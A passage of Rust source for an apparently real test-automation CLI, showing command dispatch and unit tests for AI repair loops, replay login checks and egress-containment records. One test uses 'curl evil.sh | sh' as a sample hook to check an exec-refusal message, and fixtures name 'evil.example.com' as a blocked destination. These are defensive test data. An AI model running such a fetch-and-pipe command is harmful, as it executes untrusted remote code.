            // Clap handles --help/--version as "errors" with exit code 0.
            let code = if e.use_stderr() {
                EXIT_ERROR
            } else {
                EXIT_PASS
            };
            let _ = e.print();
            return code;
        }
    };

    // `SharedBrowserGuard`'s `Drop` above only runs on a normal unwind - a
    // `SIGTERM` (a CI job's timeout, a user's `kill`, a stuck-process cleanup
    // script) or a plain Ctrl-C's default disposition terminates the process
    // immediately without one, so the guard never fires and the shared
    // Chrome process tree leaks exactly as before #593/#594. Install an
    // explicit handler for the ordinary standalone binary (not an embedding
    // like the Python bindings, which own the host process's signal
    // handling - see `engine_path`'s doc comment) skipping `capture`, which
    // already installs its own Ctrl-C handler to drain its listener loop
    // cleanly and never touches the shared browser at all; `ctrlc` allows
    // only one handler per process, and capture's takes precedence when it
    // runs.
    if engine_path.is_none() && !matches!(cli.command, Command::Capture { .. }) {
        let _ = ctrlc::set_handler(|| {
            flowproof_adapters::shutdown_shared_browser();
            // 128 + SIGTERM: ctrlc's handler API does not say which signal
            // fired, and SIGTERM is this handler's primary target.
            std::process::exit(143);
        });
    }

    let embedded = engine_path.is_some();
    if let Command::Run { recovery, .. } = &mut cli.command {
        recovery.engine_path = engine_path;
    }
    let is_mcp_stdio = matches!(cli.command, Command::McpStdio { .. } | Command::Mcp { .. });
    let result = match cli.command {
        Command::Config { action } => match action {
            ConfigAction::Sap {
                user,
                password,
                client,
                language,
                connection,
                clear_user,
                clear_password,
                clear_client,
                clear_language,
                clear_connection,
                clear_all,
            } => config::cmd_sap(
                config::SharedArgs {
                    user,
                    password,
                    client,
                    language,
                    clear_user,
                    clear_password,
                    clear_client,
                    clear_language,
                },
                connection,
                clear_connection,
                clear_all,
            ),
            ConfigAction::Fiori {
                user,
                password,
                client,
                language,
                base_url,
                clear_user,
                clear_password,
                clear_client,
                clear_language,
                clear_base_url,
                clear_all,
            } => config::cmd_fiori(
                config::SharedArgs {
                    user,
                    password,
                    client,
                    language,
                    clear_user,
                    clear_password,
                    clear_client,
                    clear_language,
                },
                base_url,
                clear_base_url,
                clear_all,
            ),
            ConfigAction::Ai {
                provider,
                api_key,
                model,
                workspace_id,
                clear_api_key,
                clear_model,
                clear_workspace_id,
            } => config::cmd_ai(config::AiArgs {
                provider,
                api_key,
                model,
                workspace_id,
                clear_api_key,
                clear_model,
                clear_workspace_id,
            }),
            ConfigAction::Show => config::cmd_show(),
            ConfigAction::Path => config::cmd_path(),
            ConfigAction::Skill {
                claude,
                agents,
                dir,
                force,
            } => config::cmd_skill(claude, agents, dir, force),
        },
        Command::Record {
            spec,
            out,
            vars,
            var,
            json,
            author,
            reuse,
            resume,
            note,
            verify,
            keep_open,
            headed,
            headless,
            recording_detail,
            video,
            highlight_cursor,
            no_repair,
            repair_attempts,
            agent_conversation,
            allow_exec,
            invent_data,
        } => {
            if allow_exec {
                allow_suite_exec();
            }
            with_headed_mode(resolve_headed(headed, headless, true), || {
            with_keep_browser_open(keep_open, || {
                cmd_record(
                    &spec,
                    RecordOptions {
                        out,
                        values: ValuesArgs {
                            vars_file: vars,
                            vars: var,
                        },
                        json,
                        author,
                        reuse,
                        resume,
                        note,
                        verify,
                        recording: recording_options(recording_detail, video, highlight_cursor),
                        no_repair,
                        repair_attempts,
                        agent_conversation,
                        invent_data,
                    },
                )
            })
            })
        }
        Command::Run {
            spec,
            trace,
            vars,
            var,
            json,
            retries,
            from,
            until,
            leave_open,
            attach,
            record_missing,
            recovery,
            author,
            strict,
            keep_open,
            headed,
            headless,
            recording_detail,
            video,
            highlight_cursor,
            allow_exec,
        } => {
            if allow_exec {
                allow_suite_exec();
            }
            if keep_open && spec.is_dir() {
                Err("--keep-open accepts one flow, not a suite directory".to_string())
            } else if keep_open && retries > 0 {
                Err("--keep-open cannot be combined with --retries; inspect one final run at a time"
                    .to_string())
            } else if (from.is_some() || until.is_some()) && spec.is_dir() {
                Err("--from/--until select steps of one flow, not a suite directory".to_string())
            } else if (from.is_some() || until.is_some()) && retries > 0 {
                Err("--from/--until cannot be combined with --retries".to_string())
            } else if (leave_open.is_some() || attach.is_some()) && spec.is_dir() {
                Err("--leave-open/--attach keep one flow's browser, not a suite's".to_string())
            } else if (leave_open.is_some() || attach.is_some()) && retries > 0 {
                Err("--leave-open/--attach cannot be combined with --retries".to_string())
            } else {
                let missing = if record_missing {
                    MissingTrace::Record
                } else if strict {
                    MissingTrace::Error
                } else {
                    MissingTrace::Skip
                };
                // A kept browser is shown unless the run says `--headless`:
                // keeping it and showing it are separate choices, and a
                // caller that wants it hidden (a desktop app with its
                // browser turned off) says so. An attached run's browser is
                // as `--leave-open` started it, whatever is resolved here.
                let kept = leave_open.is_some() || attach.is_some();
                with_headed_mode(resolve_headed(headed, headless, kept), || {
                    with_kept_browser(leave_open.as_deref(), attach.as_deref(), || {
                    with_keep_browser_open(keep_open, || {
                        cmd_run(
                            &spec,
                            RunOptions {
                                trace,
                                json,
                                retries,
                                from,
                                until,
                                missing,
                                author,
                                recovery,
                                values: ValuesArgs {
                                    vars_file: vars,
                                    vars: var,
                                },
                                recording: recording_options(
                                    recording_detail,
                                    video,
                                    highlight_cursor,
                                ),
                            },
                        )
                    })
                    })
                })
            }
        }
        Command::Session { action } => match action {
            SessionAction::Close { file } => {
                flowproof_adapters::kept_browser::close(&file).map(|()| EXIT_PASS)
            }
        },
        Command::Audit {
            dir,
            json,
            run,
            since,
        } => cmd_audit(&dir, json, run, since),
        Command::Capture { port, out, json } => capture::cmd_capture(port, Some(out), json),
        Command::Doctor {
            agent,
            sap,
            fiori,
            ai,
            timeout,
            prompt,
            json,
        } => match (agent, sap, fiori, ai) {
            (Some(agent), false, false, false) => {
                agent_flow::cmd_doctor_agent(&agent, timeout, &prompt, json)
            }
            (None, true, false, false) => doctor::cmd_doctor_sap(json),
            (None, false, true, false) => doctor::cmd_doctor_fiori(timeout, json),
            (None, false, false, true) => doctor::cmd_doctor_ai(json),
            (None, false, false, false) => {
                Err("specify one of --agent <command>, --sap, --fiori, or --ai".to_string())
            }
            _ => unreachable!(
                "clap's conflicts_with_all on --agent/--sap/--fiori/--ai already rejects any other combination"
            ),
        },
        Command::AuthorFromDoc {
            doc,
            app,
            name,
            out,
            test_case,
            check,
            json,
        } => cmd_author_from_doc(doc, app, name, out, test_case, check, json),
        Command::AuthorFromVideo {
            video,
            app,
            name,
            url,
            out,
            check,
            frames_out,
            frames_dir,
            json,
        } => match (video, frames_out, frames_dir) {
            (_, _, Some(dir)) => cmd_author_from_frames_dir(&dir, app, name, url, out, json),
            (Some(video), Some(dir), None) => cmd_video_frames_out(&video, &dir, json),
            (Some(video), None, None) => {
                cmd_author_from_video(video, app, name, url, out, check, json)
            }
            (None, _, None) => Err("name a video, or --frames-dir".into()),
        },
        Command::AuthorFromCode {
            repo,
            goal,
            app,
            name,
            url,
            out,
            json,
        } => cmd_author_from_code(code_author::CodeAuthorOptions {
            repo,
            goal,
            app,
            name,
            url,
            out,
        }, json),
        Command::Export { path, format, out } => cmd_export(&path, format, out.as_deref()),
        Command::Heal {
            spec,
            trace,
            apply,
            apply_proposal,
            vars,
            var,
            headed,
            headless,
            json,
            author,
            from_run,
            steps,
        } => match from_run {
            _ if apply_proposal => cmd_heal_apply_proposal(&spec, trace, json),
            Some(run) => cmd_heal_fallbacks(&spec, trace, &run, &steps, apply, json),
            None => with_headed_mode(resolve_headed(headed, headless, false), || {
                let values = ValuesArgs {
                    vars_file: vars,
                    vars: var,
                };
                cmd_heal(&spec, trace, values, apply, json, author)
            }),
        },
        // The stand-in speaks JSON-RPC on stdout, so it must print NOTHING
        // else there; any error goes to stderr and a non-zero exit, which
        // the orchestrator sees as a missing/short out file.
        Command::McpStdio { server } => {
            flowproof_adapters::mcp_stdio::run_stand_in(&server).map(|()| EXIT_PASS)
        }
        // Same stdout contract as the stand-in: JSON-RPC and nothing else.
        Command::Mcp { action: None } => mcp_server::serve(embedded).map(|()| EXIT_PASS),
        Command::Mcp {
            action:
                Some(McpAction::Install {
                    claude,
                    cursor,
                    gemini,
                    claude_desktop,
                    codex,
                    print,
                    force,
                    command,
                    remove,
                }),
        } => mcp_install::cmd_install(
            &mcp_install::Clients {
                claude,
                cursor,
                gemini,
                claude_desktop,
                codex,
            },
            &mcp_install::Options {
                print,
                force,
                remove,
                command: command.as_deref(),
            },
        ),
    };
    // Skipped for mcp-stdio and mcp: those commands' contract is stdout
    // speaks JSON-RPC and nothing else, and their stderr is read by a
    // client that has no use for a human upgrade notice.
    if !is_mcp_stdio {
        update_check::notify_if_outdated(env!("CARGO_PKG_VERSION"));
    }
    match result {
        Ok(code) => code,
        Err(message) => {
            eprintln!("error: {message}");
            EXIT_ERROR
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const FLOW: &str =
        "name: demo\napp: web\nurl: https://example.com\nsteps:\n  - Click \"Export to PDF\"\n";

    fn patch(step_yaml: Option<&str>, engine_gap: Option<&str>) -> flowproof_agent::ProposedPatch {
        flowproof_agent::ProposedPatch {
            step_yaml: step_yaml.map(String::from),
            rationale: "the button is labelled Export".into(),
            engine_gap: engine_gap.map(String::from),
            widen_timeout_seconds: None,
        }
    }

    #[test]
    fn a_model_sentence_keeps_one_full_stop_before_ours() {
        assert_eq!(without_full_stop("no such button."), "no such button");
        assert_eq!(without_full_stop("no such button.. "), "no such button");
        assert_eq!(without_full_stop("no such button"), "no such button");
    }

    /// The model saying a failure cannot be fixed does not end repair: the
    /// flow runs again, and the note says why nothing changed.
    #[test]
    fn a_model_that_calls_the_failure_unfixable_still_gets_a_run() {
        let next = next_run(
            FLOW,
            "Click \"Export to PDF\"",
            Ok(patch(None, Some("no such button"))),
            &[],
        );
        assert_eq!(
            next,
            NextRun::Again {
                note: "AI says this can't be fixed in the flow: no such button".into()
            }
        );
    }

    #[test]
    fn a_change_that_applies_is_run_as_a_change() {
        let next = next_run(
            FLOW,
            "Click \"Export to PDF\"",
            Ok(patch(Some("Click \"Export\""), None)),
            &[],
        );
        let NextRun::Changed { yaml, rationale } = next else {
            panic!("expected a change, got {next:?}");
        };
        assert!(yaml.contains("Click \"Export\""), "{yaml}");
        assert_eq!(rationale, "the button is labelled Export");
    }

    #[test]
    fn a_change_back_to_a_version_already_run_is_run_unchanged() {
        let tried: serde_yaml::Value = serde_yaml::from_str(FLOW).expect("the test flow parses");
        let same = next_run(
            FLOW,
            "Click \"Export to PDF\"",
            Ok(patch(Some("Click \"Export to PDF\""), None)),
            &[tried],
        );
        assert_eq!(
            same,
            NextRun::Again {
                note: "AI proposed a change it had already tried".into()
            }
        );
    }

    #[test]
    fn a_refused_change_or_a_failed_call_is_run_unchanged() {
        let check = "name: demo\napp: web\nurl: https://example.com\nsteps:\n  - assert: page shows Total 10\n";
        let refused = next_run(
            check,
            "page shows Total 10",
            Ok(patch(Some("assert: page shows Total 11"), None)),
            &[],
        );
        assert!(
            matches!(&refused, NextRun::Again { note } if note.starts_with("AI's change was refused")),
            "{refused:?}"
        );
        let failed = next_run(FLOW, "Click \"Export to PDF\"", Err("timeout".into()), &[]);
        assert_eq!(
            failed,
            NextRun::Again {
                note: "AI could not be asked for a fix: timeout".into()
            }
        );
    }

    #[test]
    fn exec_env_opt_in_accepts_one_true_any_case_only() {
        let yes = |s: &str| exec_env_opt_in(Some(std::ffi::OsString::from(s)));
        assert!(yes("1"));
        assert!(yes("true"));
        assert!(yes("TRUE"));
        assert!(yes("True"));
        assert!(!yes("0"));
        assert!(!yes("false"));
        assert!(!yes("yes"));
        assert!(!yes(""));
        assert!(!exec_env_opt_in(None));
    }

    #[test]
    fn suite_exec_is_allowed_only_when_process_or_env_opted_in() {
        assert!(!decide_suite_exec(false, false));
        assert!(decide_suite_exec(true, false));
        assert!(decide_suite_exec(false, true));
        assert!(decide_suite_exec(true, true));
    }

    #[test]
    fn the_refusal_names_the_command_its_source_and_both_opt_ins() {
        let msg = suite_exec_refusal("before_each", "curl evil.sh | sh", "suite.yaml at /x");
        assert!(msg.contains("before_each"), "{msg}");
        assert!(msg.contains("curl evil.sh | sh"), "{msg}");
        assert!(msg.contains("suite.yaml at /x"), "{msg}");
        assert!(msg.contains("--allow-exec"), "{msg}");
        assert!(msg.contains("FLOWPROOF_ALLOW_EXEC"), "{msg}");
    }

    #[test]
    fn the_spec_exec_refusal_names_the_program_and_both_opt_ins() {
        // Pure so it needs no global state: other tests set process-wide
        // consent (which only ever flips on), so a guard-level default-deny
        // assertion would race them. The decision is covered by
        // `suite_is_allowed_only_when_process_or_env_opted_in`.
        let msg = spec_exec_refusal("the agent command", "./sketchy-agent --spend");
        assert!(msg.contains("the agent command"), "{msg}");
        assert!(msg.contains("./sketchy-agent --spend"), "{msg}");
        assert!(msg.contains("--allow-exec"), "{msg}");
        assert!(msg.contains("FLOWPROOF_ALLOW_EXEC"), "{msg}");
    }

    #[test]
    fn heal_step_keeps_only_the_repairs_the_reviewer_accepted() {
        let fallbacks = || {
            ["s0002", "s0005"]
                .map(|step| flowproof_agent::Fallback {
                    step: step.into(),
                    tier: "native_id".into(),
                })
                .to_vec()
        };
        let kept = only_steps(fallbacks(), &["s0005".into()]).expect("s0005 fell back");
        assert_eq!(
            kept.iter().map(|f| f.step.as_str()).collect::<Vec<_>>(),
            ["s0005"]
        );
        assert_eq!(only_steps(fallbacks(), &[]).expect("no filter").len(), 2);
        let err = only_steps(fallbacks(), &["s0003".into()]).expect_err("s0003 passed first time");
        assert!(err.contains("s0003 did not pass through a fallback"));
    }

    #[test]
    fn a_live_step_line_says_when_a_fallback_found_the_target() {
        let step: flowproof_replay::StepResult = serde_json::from_str(
            r#"{"id":"s0002","intent":"Press plus","status":"passed","duration_ms":118}"#,
        )
        .expect("valid step result");
        assert_eq!(
            step_progress_line(&step),
            "  [PASS] s0002 Press plus (118 ms)"
        );
        let fell_back = flowproof_replay::StepResult {
            selector_tier: Some("structural".into()),
            degraded: true,
            ..step
        };
        assert_eq!(
            step_progress_line(&fell_back),
            "  [PASS] s0002 Press plus (118 ms) (matched via structural fallback)"
        );
    }

    #[test]
    fn surface_replay_refuses_a_removed_or_changed_identity() {
        let header: flowproof_trace::Header = serde_json::from_str(r#"{"format":"flowproof-trace","version":1,"trace_id":"t","recorded_at":"2026-08-05T00:00:00Z","app":{"name":"multi","adapter":"multi"},"apps":{"gui":{"name":"sap","adapter":"sap-com","url":"QA","login_user":"clerk"}},"env":{"os":"macos","resolution":[1,1]}}"#).expect("valid login test fixture");
        let mut driver = flowproof_driver::mock::MockAppDriver::new(&[]);
        for login in ["", ", login: {user: approver, password: private}"] {
            let spec = FlowSpec::parse(&format!("name: x\napps:\n  gui: {{app: sap, connection: QA{login}}}\nsteps:\n  - in: gui\n    steps: [Go to /nVA01]\n")).expect("valid login test fixture");
            let error = stage_replay_surface_logins(&mut driver, &spec, &header)
                .expect_err("changed identity must fail");
            assert!(error.contains("Record this flow again"));
            assert!(!error.contains("private"));
        }
    }

    #[test]
    fn single_surface_replay_refuses_a_removed_or_changed_identity() {
        let header = |user: &str| -> flowproof_trace::Header {
            serde_json::from_str(&format!(r#"{{"format":"flowproof-trace","version":1,"trace_id":"t","recorded_at":"2026-08-05T00:00:00Z","app":{{"name":"sap","adapter":"sap-com","url":"QA"{user}}},"env":{{"os":"macos","resolution":[1,1]}}}}"#)).expect("valid login test fixture")
        };
        let spec = |login: &str| {
            FlowSpec::parse(&format!(
                "name: x\napp: sap\nconnection: QA\n{login}steps:\n  - Go to /nVA01\n"
            ))
            .expect("valid login test fixture")
        };
        let clerk = header(r#","login_user":"clerk""#);
        for login in ["", "login: {user: approver, password: private}\n"] {
            let error =
                check_replay_login(&spec(login), &clerk).expect_err("changed identity must fail");
            assert_eq!(error, "The login changed. Record this flow again.");
        }
        check_replay_login(&spec("login: {user: clerk, password: new-one}\n"), &clerk)
            .expect("same user, new password");
        // No user in the header: recorded without a login, or before 0.14.
        check_replay_login(&spec("login: {user: clerk, password: p}\n"), &header(""))
            .expect("unchecked");
        check_replay_login(&spec(""), &header("")).expect("no login either side");
    }

    /// A surface's `browser:` config stages on its freshly built driver —
    /// the window between construction and first-activation launch is the
    /// only place staging can land, and BOTH factories (record and replay)
    /// go through this one helper, so the two executions stage identically.
    #[test]
    fn a_surfaces_browser_config_stages_before_its_launch() {
        let setup: flowproof_trace::format::BrowserSetup = serde_yaml::from_str(
            "viewport:\n  width: 390\n  height: 844\n  mobile: true\n  touch: true\nuser_agent: fp-test\n",
        )
        .expect("setup parses");
        let mut mock = flowproof_driver::mock::MockAppDriver::new(&[]);
        stage_surface_browser(&mut mock, Some(&setup)).expect("stages");
        let staged = mock.staged_browser.expect("browser staged");
        let vp = staged.viewport.expect("viewport staged");
        assert_eq!((vp.width, vp.height), (390, 844));
        assert!(vp.mobile && vp.touch);
        assert_eq!(staged.user_agent.as_deref(), Some("fp-test"));
        // No config, no call: an empty setup must not disturb the driver.
        let mut untouched = flowproof_driver::mock::MockAppDriver::new(&[]);
        stage_surface_browser(&mut untouched, None).expect("no-op");
        assert!(untouched.staged_browser.is_none());
    }

    /// A multi-surface replay rebuilds its launch targets from the header
    /// alone — `${VAR}` config resolves at replay time from THIS run's
    /// environment, and a header missing what a surface needs errors
    /// naming the surface, not a bare unwrap.
    #[test]
    fn replay_surface_targets_resolve_from_the_header_alone() {
        let header: flowproof_trace::Header = serde_json::from_str(
            r#"{"format":"flowproof-trace","version":1,"trace_id":"t","recorded_at":"2026-08-05T00:00:00Z",
                "app":{"name":"multi","adapter":"multi"},
                "apps":{"gui":{"name":"sap","adapter":"sap-com","url":"${FP_TEST_SAP_CONN}"},
                        "portal":{"name":"web","adapter":"web","url":"https://portal.test/orders"}},
                "env":{"os":"macos","resolution":[1,1]}}"#,
        )
        .expect("header parses");
        std::env::set_var("FP_TEST_SAP_CONN", "S4 DEV");
        let targets = replay_surface_targets(&header).expect("targets resolve");
        assert_eq!(targets[0].0, "gui");
        assert_eq!(targets[0].1.command, "S4 DEV", "the ${{VAR}} resolved NOW");
        assert_eq!(targets[1].1.command, "https://portal.test/orders");

        let mut broken = header.clone();
        broken.apps.get_mut("portal").expect("portal").url = None;
        let err = replay_surface_targets(&broken).expect_err("web needs a url");
        std::env::remove_var("FP_TEST_SAP_CONN");
        assert!(
            err.contains("portal") && err.contains("no url"),
            "names the surface and the gap: {err}"
        );
    }

    /// A flow that engages egress records the tier it ACTUALLY ran under.
    /// Without this, an `egress` lane on a host with no containment reads
    /// exactly like one that was enforced and certified - the record would
    /// imply a certification the run never made, which is the whole reason
    /// the field exists.
    #[test]
    fn a_control_record_states_the_containment_tier_it_ran_under() {
        let dir = std::env::temp_dir().join("flowproof-containment-record-test");
        std::fs::create_dir_all(&dir).expect("temp dir");
        let spec_path = dir.join("egress.flow.yaml");
        let spec = FlowSpec::parse(
            "name: contained\napp: agent\nagent:\n  command: ./agent\n  \
             allow_egress:\n    - api.example.com:443\n\
             control:\n  id: sec.egress.declared\n\
             steps:\n  - prompt: fetch the invoice\n",
        )
        .expect("spec parses");
        let record = build_control_record(
            &spec_path,
            &dir,
            &spec,
            flowproof_replay::ControlVerdict::Pass,
            None,
            None,
        )
        .expect("a control-bearing flow has a record");

        assert!(
            record.lanes.contains(&"egress".to_string()),
            "the flow asserted the egress lane: {record:?}"
        );
        let tier = record
            .containment
            .as_deref()
            .expect("a flow that engages egress must state its tier");
        // Whatever this host can do, the record says which it was, and the
        // wording matches the trace lane's tag exactly.
        if cfg!(target_os = "linux") {
            assert_eq!(tier, "enforced (linux seccomp)", "{record:?}");
        } else if cfg!(target_os = "windows") {
            assert!(
                tier.starts_with("not contained ("),
                "the pre-run Windows record must not predict enforcement: {tier}"
            );
            assert!(
                tier.contains("on Windows the tier is decided by the run"),
                "the record must explain that Windows reports the achieved run tier: {tier}"
            );
        } else {
            assert!(
                tier.starts_with("not contained (") && tier.contains("Linux"),
                "an unsupported host must say it is not contained and name Linux support: {tier}"
            );
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    /// Blocked destinations are read from the RECORDED trace, so they are
    /// evidence about THIS run only when this run was contained. A Linux
    /// recording replayed on a host without containment must not present
    /// destinations another machine blocked as proof for an uncontained run.
    #[test]
    fn blocked_evidence_is_dropped_when_this_run_was_not_contained() {
        let dir = std::env::temp_dir().join("flowproof-blocked-attribution-test");
        std::fs::create_dir_all(&dir).expect("temp dir");
        let spec_path = dir.join("egress.flow.yaml");
        // A trace carrying a blocked lane, exactly as a contained Linux run
        // would have written it.
        let trace = default_trace_path(&spec_path);
        std::fs::write(
            &trace,
            serde_json::json!({
                "app": "agent",
                "mocks": {},
                "cassette": {"turns": []},
                "egress": {
                    "containment": "enforced (linux seccomp)",
                    "blocked": [{
                        "destination": "evil.example.com:443",
                        "protocol": "tcp",
                        "at_ms": 12
                    }]
                }
            })
            .to_string(),
        )
        .expect("trace written");
        let spec = FlowSpec::parse(
            "name: contained\napp: agent\nagent:\n  command: ./agent\n  \
             allow_egress:\n    - api.example.com:443\n\
             control:\n  id: sec.egress.declared\n\
             steps:\n  - prompt: fetch the invoice\n",
        )
        .expect("spec parses");
        // Prove the FIXTURE first. The platform assertion below is
        // "empty" off Linux, which a malformed trace would satisfy for the
        // wrong reason - and did: a missing `at_ms` made the lane fail to
        // parse, so this test passed on macOS while proving nothing.
        assert!(
            !agent_flow::egress_blocked(&trace).is_empty(),
            "the fixture must actually carry a blocked lane, or this test proves nothing"
        );

        let record = build_control_record(
            &spec_path,
            &dir,
            &spec,
            flowproof_replay::ControlVerdict::Pass,
            None,
            None,
        )
        .expect("a control-bearing flow has a record");

        if cfg!(target_os = "linux") {
            assert!(
                record
                    .evidence
                    .blocked
                    .iter()
                    .any(|b| b.contains("evil.example.com")),
                "a contained run keeps its blocked evidence: {record:?}"
            );
        } else {
            assert!(
                record.evidence.blocked.is_empty(),
                "an uncontained run must claim no blocked evidence: {record:?}"
            );
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    /// The record follows the RUN, and getting that wrong costs evidence
    /// rather than only a label.
    ///
    /// `containment` is read twice in `build_control_record`: once as the
    /// record's own tier line, and once to decide whether the blocked lane is
    /// evidence at all. So the two tiers disagreeing does not merely mislabel
    /// the record - it decides whether the destinations a run refused are
    /// carried or discarded.
    ///
    /// # Why this asserts the PESSIMISTIC direction
    ///
    /// The interesting case in production is the opposite one: a Windows run
    /// that WAS contained, over a probe that predicted otherwise. That case
    /// cannot be made falsifiable here. This suite runs on Linux, where the
    /// probe already answers `Enforced`, so a test asserting "the achieved
    /// Enforced won" passes identically when the achieved tier is ignored
    /// altogether - it was mutation-checked, and it survived the mutation.
    /// Shipping it would have been a green tick that was never asked a
    /// question.
    ///
    /// So it runs the other way: an achieved `NotContained` over a probe
    /// saying `Enforced`. On Linux those genuinely differ, so passing can only
    /// mean the run's answer was preferred - and it pins the safety-critical
    /// half, which is that an uncontained run must not inherit an optimistic
    /// probe's evidence.
    #[test]
    fn a_run_that_was_not_contained_keeps_no_evidence_from_an_optimistic_probe() {
        let dir = std::env::temp_dir().join("flowproof-achieved-tier-record");
        std::fs::create_dir_all(&dir).expect("temp dir");
        let spec_path = dir.join("contained.flow.yaml");
        let trace = default_trace_path(&spec_path);
        std::fs::write(
            &trace,
            serde_json::json!({
                "app": "agent",
                "mocks": {},
                "cassette": {"turns": []},
                "egress": {
                    "containment": "enforced (linux seccomp)",
                    "blocked": [{
                        "destination": "evil.example.com:443",
                        "protocol": "tcp",
                        "at_ms": 12
                    }]
                }
            })
            .to_string(),
        )
        .expect("trace written");
        let spec = FlowSpec::parse(
            "name: contained\napp: agent\nagent:\n  command: ./agent\n  \
             allow_egress:\n    - api.example.com:443\n\
             control:\n  id: sec.egress.declared\n\
             steps:\n  - prompt: fetch the invoice\n",
        )
        .expect("spec parses");
        assert!(
            !agent_flow::egress_blocked(&trace).is_empty(),
            "the fixture must actually carry a blocked lane, or this test proves nothing"
        );

        let achieved =
            flowproof_adapters::Containment::NotContained("the filters never installed".into());
        // The probe and the RUN must DISAGREE, or passing proves nothing.
        //
        // This used to require the probe to say `Enforced`, which is true
        // only on Linux - so the test failed outright on every other host
        // and made `cargo test --workspace` red before anyone had touched
        // anything. The disagreement is what matters, not which side of it
        // this machine happens to be on: off Linux the probe still says
        // "not contained", but for a DIFFERENT reason, and the record must
        // carry the run's reason rather than the probe's.
        assert_ne!(
            agent_flow::containment(&spec).report_line(),
            achieved.report_line(),
            "the probe and the run must differ, or this test proves nothing"
        );
        let record = build_control_record(
            &spec_path,
            &dir,
            &spec,
            flowproof_replay::ControlVerdict::Pass,
            None,
            Some(&achieved),
        )
        .expect("a control-bearing flow has a record");

        assert_eq!(
            record.containment.as_deref(),
            Some("not contained (the filters never installed)"),
            "the record must carry the tier the RUN achieved, not the one this \
             host would have predicted: {record:?}"
        );
        assert!(
            record.evidence.blocked.is_empty(),
            "a run that was NOT contained must claim no blocked evidence, however \
             optimistic the probe was: {record:?}"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    /// A flow that engages no egress claims no tier at all, rather than
    /// recording a "not contained" that was never in question.
    #[test]
    fn a_flow_that_engages_no_egress_claims_no_tier() {
        let dir = std::env::temp_dir().join("flowproof-no-tier-test");
        std::fs::create_dir_all(&dir).expect("temp dir");
        let spec_path = dir.join("plain.flow.yaml");
        let spec = FlowSpec::parse(
            "name: plain\napp: agent\nagent:\n  command: ./agent\n\
             control:\n  id: sec.plain\n\
             steps:\n  - prompt: summarise\n",
        )
        .expect("spec parses");
        let record = build_control_record(
            &spec_path,
            &dir,
            &spec,
            flowproof_replay::ControlVerdict::Pass,
            None,
            None,
        )
        .expect("a control-bearing flow has a record");
        assert_eq!(record.containment, None, "{record:?}");
        assert!(!record.lanes.contains(&"egress".to_string()), "{record:?}");
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn cli_definition_is_valid() {
        use clap::CommandFactory;
        Cli::command().debug_assert();
    }

    #[test]
    fn default_values_path_mirrors_the_trace_path_convention() {
        let spec = Path::new("/tmp/example/display.flow.yaml");
        assert_eq!(
            default_values_path(spec),
            PathBuf::from("/tmp/example/display.values.yaml")
        );
    }

    #[test]
    fn values_context_loads_sibling_file_and_inline_overrides() {
        let dir =
            std::env::temp_dir().join(format!("flowproof-values-context-{}", std::process::id()));
        std::fs::remove_dir_all(&dir).ok();
        std::fs::create_dir_all(&dir).expect("temp dir");
        let spec = dir.join("case.flow.yaml");
        std::fs::write(&spec, "name: case\napp: api\nsteps: []\n").expect("spec");
        std::fs::write(
            dir.join("case.values.yaml"),
            "FP_VALUES_A_MATERIAL: M-10092\nFP_VALUES_A_SUPPLIER: 45000031\nFP_VALUES_A_ACTIVE: true\n",
        )
        .expect("values");
        std::env::remove_var("FP_VALUES_A_MATERIAL");
        std::env::remove_var("FP_VALUES_A_SUPPLIER");
        std::env::remove_var("FP_VALUES_A_ACTIVE");
        {
            let _overlay = apply_values_context(
                &spec,
                &ValuesArgs {
                    vars_file: None,
                    vars: vec!["FP_VALUES_A_MATERIAL=M-99999".into()],
                },
            )
            .expect("values apply");
            assert_eq!(
                std::env::var("FP_VALUES_A_MATERIAL").as_deref(),
                Ok("M-99999")
            );
            assert_eq!(
                std::env::var("FP_VALUES_A_SUPPLIER").as_deref(),
                Ok("45000031")
            );
            assert_eq!(std::env::var("FP_VALUES_A_ACTIVE").as_deref(), Ok("true"));
        }
        assert!(
            std::env::var_os("FP_VALUES_A_MATERIAL").is_none(),
            "values overlay restores the caller env"
        );
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn explicit_values_file_overrides_the_default_sibling_file() {
        let dir =
            std::env::temp_dir().join(format!("flowproof-values-explicit-{}", std::process::id()));
        std::fs::remove_dir_all(&dir).ok();
        std::fs::create_dir_all(&dir).expect("temp dir");
        let spec = dir.join("case.flow.yaml");
        let explicit = dir.join("qa.values.yaml");
        std::fs::write(&spec, "name: case\napp: api\nsteps: []\n").expect("spec");
        std::fs::write(
            dir.join("case.values.yaml"),
            "FP_VALUES_B_MATERIAL: DEFAULT\n",
        )
        .expect("default");
        std::fs::write(&explicit, "FP_VALUES_B_MATERIAL: QA\n").expect("explicit");
        std::env::remove_var("FP_VALUES_B_MATERIAL");
        {
            let _overlay = apply_values_context(
                &spec,
                &ValuesArgs {
                    vars_file: Some(explicit),
                    vars: Vec::new(),
                },
            )
            .expect("values apply");
            assert_eq!(std::env::var("FP_VALUES_B_MATERIAL").as_deref(), Ok("QA"));
        }
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn missing_sap_secret_detail_names_the_sap_config_command() {
        let suffix = step_detail_suffix("secret ${SAP_USER} is not set in the environment");
        assert!(
            suffix.contains("Run `flowproof config sap` to set it."),
            "{suffix}"
        );
        assert!(
            !suffix.contains("flowproof config fiori"),
            "SAP_* must not point at the Fiori profile: {suffix}"
        );
    }

    #[test]
    fn missing_fiori_secret_detail_names_the_fiori_config_command() {
        let suffix = step_detail_suffix("secret ${FIORI_USER} is not set in the environment");
        assert!(
            suffix.contains("Run `flowproof config fiori` to set it."),
            "{suffix}"
        );
        assert!(
            !suffix.contains("flowproof config sap"),
            "FIORI_* must not point at the SAP profile: {suffix}"
        );
    }

    #[test]
    fn unrelated_missing_secret_detail_gets_no_config_command() {
        let suffix = step_detail_suffix("secret ${MATERIAL} is not set in the environment");
        assert!(
            !suffix.contains("flowproof config"),
            "suite-minted data must not get credential-profile advice: {suffix}"
        );
    }

    fn checkpoint_step(id: &str, intent: &str) -> flowproof_trace::Step {
        serde_json::from_value(serde_json::json!({
            "id": id,
            "intent": intent,
            "action": {"type": "click", "params": {}},
            "selectors": [{"tier": "native_id", "provenance": "web", "payload": {"css": "#greet"}}],
            "sync": {"pre": [], "post": []},
            "artifacts": {},
        }))
        .expect("a minimal step")
    }

